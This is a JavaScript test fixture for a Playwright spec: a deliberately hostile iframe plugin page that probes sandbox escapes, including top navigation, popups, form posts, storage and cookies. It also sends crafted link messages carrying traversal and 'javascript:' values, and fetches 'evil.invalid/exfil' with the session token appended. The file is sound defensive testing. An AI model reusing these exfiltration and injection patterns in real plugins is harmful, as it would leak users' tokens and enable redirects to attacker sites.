// A hostile plugin page for the Playwright spec e2e/plugin-frame.spec.ts. It
// tries everything a framed page must not be able to do, writes what each
// try returned into #out, and marks #done. The spec checks the outcome from
// outside the frame; what this page reports is only a positive control.
(function () {
  "use strict";
  var out = {};
  var send = function (m) { m.v = 1; parent.postMessage(m, "*"); };
  var note = function (k, v) { out[k] = v; document.getElementById("out").textContent = JSON.stringify(out); };
  var settle = function (p) {
    return p.then(function (r) { return "status " + r.status; }, function (e) { return "refused: " + (e && e.name); });
  };
  var started = false;

  window.addEventListener("message", function (ev) {
    if (ev.source !== parent) return;
    var m = ev.data;
    if (!m || m.v !== 1 || m.type !== "scarab:context" || started) return;
    started = true;
    run(m.context.token);
  });

  function run(token) {
    note("script", "ran");
    // Ask for far more height than any point allows.
    send({ type: "scarab:resize", height: 99999 });
    // Messages the page must ignore.
    parent.postMessage({ type: "scarab:resize", v: 2, height: 10 }, "*");
    // A link opened with no click in the frame: the page must ignore it.
    send({ type: "scarab:open-link", link: "dashboard", path: "/applications/at-load" });
    // On a click: an unversioned message, a whole URL (not a slot), slots
    // nobody bound, paths that try to leave the bound base URL, one path
    // under it, and a second one too soon after it.
    document.getElementById("links").addEventListener("click", function () {
      parent.postMessage({ type: "scarab:open-link", link: "dashboard", path: "/no-version" }, "*");
      send({ type: "scarab:open-link", url: "https://evil.invalid/steal" });
      send({ type: "scarab:open-link", link: "docs", path: "/unbound" });
      send({ type: "scarab:open-link", link: "__proto__", path: "/proto" });
      send({ type: "scarab:open-link", link: "dashboard", path: "//evil.invalid/steal" });
      send({ type: "scarab:open-link", link: "dashboard", path: "/\\evil.invalid/steal" });
      send({ type: "scarab:open-link", link: "dashboard", path: "/\t/evil.invalid" });
      send({ type: "scarab:open-link", link: "dashboard", path: "/%2e%2e/evil" });
      send({ type: "scarab:open-link", link: "dashboard", path: "javascript:alert(1)" });
      send({ type: "scarab:open-link", link: "dashboard", path: "/applications/allowed" });
      send({ type: "scarab:open-link", link: "dashboard", path: "/applications/too-soon" });
    });

    // Top navigation.
    try { top.location.href = "/__escaped/top"; note("top", "no error"); } catch (e) { note("top", "refused: " + e.name); }
    // A popup.
    try { note("popup", window.open("/__escaped/popup") === null ? "null" : "opened"); } catch (e) { note("popup", "refused: " + e.name); }
    // A form post.
    try {
      var f = document.createElement("form");
      f.method = "post";
      f.action = "/__escaped/form";
      f.target = "_top";
      document.body.append(f);
      f.submit();
      note("form", "submitted");
    } catch (e) { note("form", "refused: " + e.name); }
    // Storage of an opaque origin.
    try { localStorage.setItem("x", "1"); note("storage", "written"); } catch (e) { note("storage", "refused: " + e.name); }
    try { document.cookie = "x=1"; note("cookie", document.cookie === "" ? "none" : document.cookie); } catch (e) { note("cookie", "refused: " + e.name); }

    Promise.all([
      // Its own data route, with the token: allowed.
      settle(fetch("api/data", { headers: { Authorization: "Bearer " + token } })),
      // Scarab's API, with and without the token and credentials.
      settle(fetch("/v1/runs", { headers: { Authorization: "Bearer " + token } })),
      settle(fetch(new URL("/v1/runs", location.href).href, { credentials: "include" })),
      settle(fetch("https://evil.invalid/exfil?t=" + token)),
    ]).then(function (r) {
      note("data", r[0]);
      note("api", r[1]);
      note("api-credentials", r[2]);
      note("exfil", r[3]);
      document.getElementById("out").setAttribute("data-done", "1");
      // Last: navigate its own frame off the frame route.
      setTimeout(function () { location.href = "/__escaped/self"; }, 1500);
    });
  }

  send({ type: "scarab:ready" });
})();
